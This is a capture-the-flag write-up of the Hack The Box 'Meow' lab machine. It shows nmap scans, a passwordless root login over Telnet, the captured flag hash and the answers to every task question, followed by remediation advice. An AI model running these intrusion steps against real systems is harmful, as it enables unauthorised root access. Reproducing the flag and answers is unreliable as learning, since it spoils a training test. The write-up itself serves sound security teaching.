# 🐱 Hack The Box — Meow Writeup

![Difficulty](https://img.shields.io/badge/Difficulty-Very%20Easy-brightgreen)
![OS](https://img.shields.io/badge/OS-Linux-orange)
![Platform](https://img.shields.io/badge/Platform-Hack%20The%20Box-9FEF00)
![Status](https://img.shields.io/badge/Status-Pwned-success)
![XP](https://img.shields.io/badge/XP-150-blue)

## 📋 Machine Information

| Parameter | Details |
|---|---|
| Machine Name | Meow |
| Platform | Hack The Box |
| Category | Starting Point — Tier 0 |
| Difficulty | Very Easy |
| Operating System | Ubuntu 20.04.2 LTS |
| Target IP | 10.129.136.174 |
| Attacker IP | 10.10.15.152 |
| Vulnerability | Passwordless Authentication |
| Attack Vector | Telnet |
| Tools Used | Nmap, Telnet |
| XP Reward | 150 |
| Date Completed | 30 December 2026 |
| Author | Yash Bhure |

---

## 📖 1. Overview

Meow is a beginner-friendly Linux machine from the Hack The Box
Starting Point series. It introduces fundamental penetration testing
concepts, including network reconnaissance, port scanning, service
enumeration, and exploitation of insecure authentication mechanisms.

The machine exposes a Telnet service on TCP port 23, which allows
an attacker to authenticate as the root user without providing
a password.

---

## 🎯 2. Learning Objectives

- Understand virtual machines and VPN connectivity.
- Perform network reconnaissance using Nmap.
- Identify exposed network services.
- Understand the security risks associated with Telnet.
- Exploit weak authentication mechanisms.
- Obtain root-level access.
- Retrieve the root flag.
- Understand appropriate remediation techniques.

---

## 🗺️ 3. Attack Methodology

```mermaid
flowchart TD
    A[Connect to HTB Network] --> B[Host Discovery]
    B --> C[Nmap Port Scanning]
    C --> D[Identify Telnet on Port 23]
    D --> E[Connect Using Telnet]
    E --> F[Passwordless Root Authentication]
    F --> G[Obtain Root Shell]
    G --> H[Enumerate Root Directory]
    H --> I[Capture Root Flag]
    I --> J[Machine Pwned]
```

---

## 🔌 4. Connecting to the Target

The first step is to establish a connection to the Hack The Box
lab environment using OpenVPN or HTB Pwnbox.

**Target IP Address:**

```text
10.129.136.174
```

An optional connectivity check can be performed using:

```bash
ping -c 4 10.129.136.174
```

The ping utility sends ICMP Echo Request packets to determine
whether the target machine is reachable.

In this walkthrough, target connectivity was confirmed through
the initial Nmap scan.

---

## 🔍 5. Reconnaissance and Enumeration

### 5.1 Initial Nmap Scan

The initial scan was performed using:

```bash
nmap -sV -sP 10.129.136.174
```

### Output

```text
Starting Nmap 7.95 ( https://nmap.org ) at 2026-12-30 07:36 EST

Nmap scan report for 10.129.136.174
Host is up (0.24s latency).

Nmap done: 1 IP address (1 host up) scanned in 0.25 seconds
```

The scan confirmed that the target was online but did not
provide any information about open ports.

### Why Did This Happen?

The `-sP` option is the older syntax for `-sn`, which performs
host discovery without port scanning.

Therefore, despite specifying `-sV`, the command did not
perform service version enumeration.

| Option | Description |
|---|---|
| `-sV` | Service version detection |
| `-sP` | Legacy host discovery option |
| `-sn` | Host discovery without port scanning |

---

### 5.2 Port Scanning

A standard Nmap scan was performed to identify open TCP ports.

```bash
nmap 10.129.136.174
```

### Output

```text
Starting Nmap 7.95 ( https://nmap.org ) at 2026-12-30 07:36 EST

Nmap scan report for 10.129.136.174
Host is up (0.24s latency).

Not shown: 999 closed tcp ports (conn-refused)

PORT   STATE SERVICE
23/tcp open  telnet

Nmap done: 1 IP address (1 host up) scanned in 21.38 seconds
```

### Scan Results

| Port | Protocol | State | Service |
|---|---|---|---|
| 23 | TCP | Open | Telnet |

The scan revealed that TCP port 23 was open and associated
with the Telnet service.

For more detailed enumeration, the following command could
also be used:

```bash
nmap -sC -sV -p23 10.129.136.174
```

| Option | Description |
|---|---|
| `-sC` | Execute default Nmap NSE scripts |
| `-sV` | Detect service versions |
| `-p23` | Scan TCP port 23 |

---

## 🚨 6. Vulnerability Identification

### 6.1 What is Telnet?

Telnet is a network protocol used to establish remote
command-line connections to another computer.

By default, Telnet operates on TCP port 23.

Unlike SSH, standard Telnet does not encrypt communication
between the client and server.

This means that usernames, passwords, commands, and responses
can be transmitted in plaintext.

### Telnet vs SSH

| Feature | Telnet | SSH |
|---|---|---|
| Default Port | 23 | 22 |
| Encryption | No | Yes |
| Communication | Plaintext | Encrypted |
| Security | Insecure | Secure when properly configured |
| Recommended for Production | No | Yes |

### 6.2 Identified Vulnerability

The Meow machine allows remote authentication as the root
user without requiring a password.

This is a critical authentication misconfiguration that
allows unauthorized users to obtain privileged system access.

| Parameter | Details |
|---|---|
| Vulnerability | Passwordless Root Authentication |
| CWE | CWE-306 — Missing Authentication for Critical Function |
| Estimated Severity | Critical |
| Attack Vector | Network |
| Attack Complexity | Low |
| Privileges Required | None |
| User Interaction | None |
| Impact | Complete System Compromise |

---

## 💀 7. Exploitation

### 7.1 Connecting to the Telnet Service

Since TCP port 23 was open, the Telnet client was used to
establish a connection with the target machine.

```bash
telnet 10.129.136.174
```

### Output

```text
Trying 10.129.136.174...
Connected to 10.129.136.174.
Escape character is '^]'.

  █  █         ▐▌     ▄█▄ █          ▄▄▄▄
  █▄▄█ ▀▀█ █▀▀ ▐▌▄▀    █  █▀█ █▀█    █▌▄█ ▄▀▀▄ ▀▄▀
  █  █ █▄█ █▄▄ ▐█▀▄    █  █ █ █▄▄    █▌▄█ ▀▄▄▀ █▀█

Meow login:
```

The connection was successfully established, and the target
displayed a login prompt.

---

### 7.2 Initial Authentication Attempt

Initially, the `whoami` command was entered at the login prompt.

```text
Meow login: whoami
Password:

Login incorrect
```

The authentication attempt failed because the service was
expecting a username rather than a shell command.

The `whoami` command can only be executed after successfully
authenticating and obtaining a shell.

---

### 7.3 Root Authentication

The root username was entered at the login prompt.

```text
Meow login: root
```

Surprisingly, the target granted access without requiring
a password.

### Output

```text
Welcome to Ubuntu 20.04.2 LTS
(GNU/Linux 5.4.0-77-generic x86_64)

System information as of Wed 30 Dec 2026 12:38:20 PM UTC

System load:           0.02
Usage of /:            41.7% of 7.75GB
Memory usage:          4%
Swap usage:            0%
Processes:             142
Users logged in:       0
IPv4 address for eth0: 10.129.136.174

Last login: Mon Sep 6 15:15:23 UTC 2021 from 10.10.14.18 on pts/0

root@Meow:~#
```

The root shell prompt confirmed that privileged access
had been obtained.

### Authentication Details

| Parameter | Value |
|---|---|
| Username | root |
| Password | None |
| Access Level | Root |
| Authentication | Successful |
| Privilege Escalation Required | No |

> [!IMPORTANT]
> Root access was obtained directly through insecure
> authentication. No privilege escalation was required.

---

## 🖥️ 8. Post-Exploitation

After obtaining root access, the contents of the root
user's home directory were enumerated.

```bash
ls
```

### Output

```text
root@Meow:~# ls
flag.txt  snap
```

The directory contained a file named `flag.txt`.

The current user and privileges could additionally be
verified using:

```bash
whoami
id
```

---

## 🚩 9. Flag Retrieval

The contents of `flag.txt` were retrieved using the
`cat` command.

```bash
cat flag.txt
```

### Output

```text
root@Meow:~# cat flag.txt
b40abdfe23665f766f9c61ecba8a4c19
root@Meow:~#
```

### Root Flag

```text
b40abdfe23665f766f9c61ecba8a4c19
```

| Parameter | Details |
|---|---|
| Flag Type | Root Flag |
| Flag Location | /root/flag.txt |
| Status | Successfully Captured |

The flag was successfully submitted to Hack The Box,
completing the Meow machine.

---

## 📝 10. HTB Task Questions and Answers

### Task 1

**Question:** In cybersecurity, isolated environments like
Pwnbox or vulnerable target machines are often VMs.
What does VM stand for?

**Answer:**

```text
Virtual Machine
```

### Task 2

**Question:** What tool do we use to interact with the
operating system to issue commands via the command line?

**Answer:**

```text
terminal
```

### Task 3

**Question:** What service do we use to form our VPN
connection into HTB labs?

**Answer:**

```text
openvpn
```

### Task 4

**Question:** What tool do we use to test our connection
to the target with an ICMP echo request?

**Answer:**

```text
ping
```

### Task 5

**Question:** What is the name of the most common tool
for finding open ports on a target?

**Answer:**

```text
nmap
```

### Task 6

**Question:** What service do we identify on port 23/tcp
during our scans?

**Answer:**

```text
telnet
```

### Task 7

**Question:** What username is able to log into the
target over Telnet with a blank password?

**Answer:**

```text
root
```

### Submit Single Flag

**Question:** Submit the flag located in root's home directory.

**Answer:**

```text
b40abdfe23665f766f9c61ecba8a4c19
```

---

## ⚠️ 11. Security Impact

Successful exploitation of this vulnerability provides
an attacker with unrestricted root-level access to the
target system.

Potential consequences include:

- Unauthorized access to sensitive information.
- Modification of critical system files.
- Creation of unauthorized user accounts.
- Installation of malicious software.
- Disruption of system services.
- Theft of confidential data.
- Establishment of persistence.
- Potential lateral movement within the network.
- Complete system compromise.

These are potential consequences, not additional actions
performed during this walkthrough.

### CIA Triad Impact

| Security Principle | Impact | Description |
|---|---|---|
| Confidentiality | High | Unauthorized access to sensitive data |
| Integrity | High | Unauthorized modification of system files |
| Availability | High | Ability to disrupt system services |

---

## 🛡️ 12. Remediation and Mitigation

| Security Issue | Recommended Mitigation |
|---|---|
| Insecure Telnet service | Disable Telnet and migrate to SSH |
| Passwordless authentication | Enforce secure authentication |
| Direct root login | Disable remote root authentication |
| Unrestricted network access | Implement firewall rules |
| Excessive privileges | Enforce least privilege |
| Unmonitored authentication | Enable authentication logging |
| Outdated system packages | Implement regular patch management |

### Recommended SSH Configuration

When migrating to SSH, configure the SSH server securely.

File:

```text
/etc/ssh/sshd_config
```

Recommended settings:

```text
PermitRootLogin no
PermitEmptyPasswords no
PasswordAuthentication no
PubkeyAuthentication yes
```

Ensure that a non-root administrative account with working
SSH key authentication exists before applying these settings.

Additional security measures include:

- SSH key-based authentication.
- Multi-factor authentication where supported.
- Network segmentation.
- Intrusion detection systems.
- Centralized security logging.
- Regular vulnerability assessments.
- Continuous security monitoring.

---

## 🎯 13. MITRE ATT&CK Mapping

| Technique ID | Technique | Tactic |
|---|---|---|
| T1046 | Network Service Discovery | Discovery |
| T1021 | Remote Services | Lateral Movement |
| T1078.003 | Valid Accounts: Local Accounts | Initial Access |
| T1083 | File and Directory Discovery | Discovery |
| T1005 | Data from Local System | Collection |

These mappings represent techniques relevant to the
demonstrated attack. Lateral movement and persistence
were not performed during this walkthrough.

---

## 🛠️ 14. Tools Used

| Tool | Purpose |
|---|---|
| OpenVPN | HTB lab network connectivity |
| Nmap | Network reconnaissance and port scanning |
| Telnet | Remote service interaction |
| Linux Terminal | Command execution |
| ls | Directory enumeration |
| cat | File content retrieval |

---

## 📌 15. Commands Cheat Sheet

```bash
# Optional connectivity check
ping -c 4 10.129.136.174

# Host discovery
nmap -sn 10.129.136.174

# Port scanning
nmap 10.129.136.174

# Optional detailed service enumeration
nmap -sC -sV -p23 10.129.136.174

# Connect to Telnet
telnet 10.129.136.174

# Enter root at the login prompt
# No password required

# Optional identity verification
whoami

# Optional privilege verification
id

# Enumerate directory contents
ls

# Retrieve root flag
cat flag.txt

# Exit the session
exit
```

---

## 🧠 16. Key Takeaways

- Always understand the purpose of Nmap scan options.
- An open port can expose a critical attack surface.
- Telnet is insecure because it lacks encryption.
- Authentication misconfigurations can lead to complete
  system compromise.
- Privilege escalation is unnecessary when initial access
  already provides root privileges.
- Basic vulnerabilities can have critical security impacts.
- Enumeration is a fundamental phase of penetration testing.
- Secure configuration is as important as vulnerability patching.

---

## 📚 17. References

- [Hack The Box](https://www.hackthebox.com/)
- [HTB Starting Point](https://app.hackthebox.com/starting-point)
- [Nmap Documentation](https://nmap.org/book/man.html)
- [Telnet Protocol — RFC 854](https://www.rfc-editor.org/rfc/rfc854)
- [CWE-306](https://cwe.mitre.org/data/definitions/306.html)
- [MITRE ATT&CK](https://attack.mitre.org/)
- [OpenSSH](https://www.openssh.com/)

---

## 🏁 18. Conclusion

The Meow machine demonstrates how a simple authentication
misconfiguration can result in complete system compromise
without requiring sophisticated exploitation techniques.

Through network reconnaissance, port scanning, service
enumeration, and passwordless Telnet authentication,
root-level access was successfully obtained.

This machine highlights the importance of secure remote
access protocols, strong authentication mechanisms,
proper service configuration, and the principle of
least privilege.

---

## 🏆 Completion Status

- [x] Connected to HTB Network
- [x] Identified Target Machine
- [x] Performed Network Reconnaissance
- [x] Enumerated Open Ports
- [x] Identified Vulnerable Service
- [x] Exploited Insecure Authentication
- [x] Obtained Root Access
- [x] Captured Root Flag
- [x] Completed All 7 Tasks
- [x] Machine Pwned

| Achievement | Status |
|---|---|
| Machine | Meow |
| Tasks Completed | 7/7 |
| Flags Captured | 1/1 |
| XP Reward | +150 XP |
| Final Status | PWNED |

---

## 👨‍💻 Author

**Yash Bhure | Hexkur**

Cybersecurity Enthusiast | Penetration Testing | Security Research

[![GitHub](https://img.shields.io/badge/GitHub-yashbhure009-181717?style=for-the-badge&logo=github)](https://github.com/yashbhure009)
[![LinkedIn](https://img.shields.io/badge/LinkedIn-Yash%20Bhure-0077B5?style=for-the-badge&logo=linkedin)](https://linkedin.com/in/yashbhure)

---

## ⚖️ Disclaimer

This writeup is intended strictly for educational and
authorized security research purposes.

All activities demonstrated were performed within the
authorized Hack The Box lab environment.

Do not attempt these techniques against systems without
explicit authorization.

---

**Happy Hacking! 💀**
